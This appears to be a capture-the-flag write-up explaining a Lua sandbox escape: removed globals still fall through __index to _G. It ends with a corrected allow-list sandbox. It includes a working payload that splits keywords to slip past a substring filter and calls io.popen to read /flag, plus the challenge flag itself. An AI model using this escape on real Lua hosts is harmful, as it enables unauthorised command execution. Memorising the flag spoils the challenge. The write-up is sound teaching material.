# paperdesk lua console — solution

```
rectf26{lu4_s4ndb0x_f4llthr0ugh_1s_th3_bug}
```

## 1. The sandbox is a proxy, not a copy

```lua
local env = setmetatable({}, { __index = _G })
for _, k in ipairs({ "os", "io", "debug", "package", "require",
                     "load", "loadfile", "dofile" }) do
  env[k] = nil          -- "removed"
end
```

`env[k] = nil` does not create a key, so `env` stays an empty table. Every
lookup that misses it falls through `__index` — to the real `_G`. The globals
were never removed; the sandbox simply has no opinion about them.

The same mistake shows up in every "sandbox by shadowing" design: clearing a key
in the proxy does not stop the fallthrough, it just stops the *shadow*. To
actually remove `os` you have to stop the delegation (`__index` to a curated
table, not to `_G`), or set `os = false` as a sentinel, or run the chunk in a
separate state.

## 2. The text filter is a separate, easier obstacle

`os`, `io`, `popen`, `execute`, `cat`, `flag` are rejected as substrings, so the
payload assembles the names with `..`:

```lua
print(_G["i".."o"]["po".."pen"]("c".."at /fl".."ag"):read("a"))
```

* `_G` is reachable through the fallthrough (`_G._G` is `_G`);
* `"i".."o"` is the `io` table, `"po".."pen"` is `io.popen`;
* the handle's `:read("a")` returns the whole output, and `print` comes from the
  real globals too.

`os.execute` would also work, but it only returns an exit status, not the file.

```
$ python3 solution/solve.py
[*] payload: print(_G["i".."o"]["po".."pen"]("c".."at /fl".."ag"):read("a"))
paperdesk lua console 0.4 (Lua 5.4)
One expression per line.
> rectf26{lu4_s4ndb0x_f4llthr0ugh_1s_th3_bug}
```

## 3. What the correct sandbox looks like

```lua
local env = {}
for _, k in ipairs({ "print", "tostring", "tonumber", "string", "table", "math" }) do
  env[k] = _G[k]                 -- an allow-list, copied
end
-- no metatable, no __index: a missing key is nil, which is what "removed" means
local chunk = load(src, "sandbox", "t", env)
```

An allow-list of *copied* values has no delegation to fall through, and reading
`/flag` requires a permission the process does not have.

## References

* Lua 5.4 reference manual, `load` and the `env` parameter (how the sandbox
  table is supplied): <https://www.lua.org/manual/5.4/manual.html#pdf-load>
* Lua 5.4 reference manual, metatables and `__index`:
  <https://www.lua.org/manual/5.4/manual.html#2.4>
* Programming in Lua, *Sandboxes* — the chapter that describes exactly this
  delegation pattern and why it must be an allow-list:
  <https://www.lua.org/pil/14.3.html>
* OWASP, *Code injection*:
  <https://owasp.org/www-community/attacks/Code_Injection>
* Lua `io.popen` / `os.execute` in the standard library:
  <https://www.lua.org/manual/5.4/manual.html#pdf-io.popen>
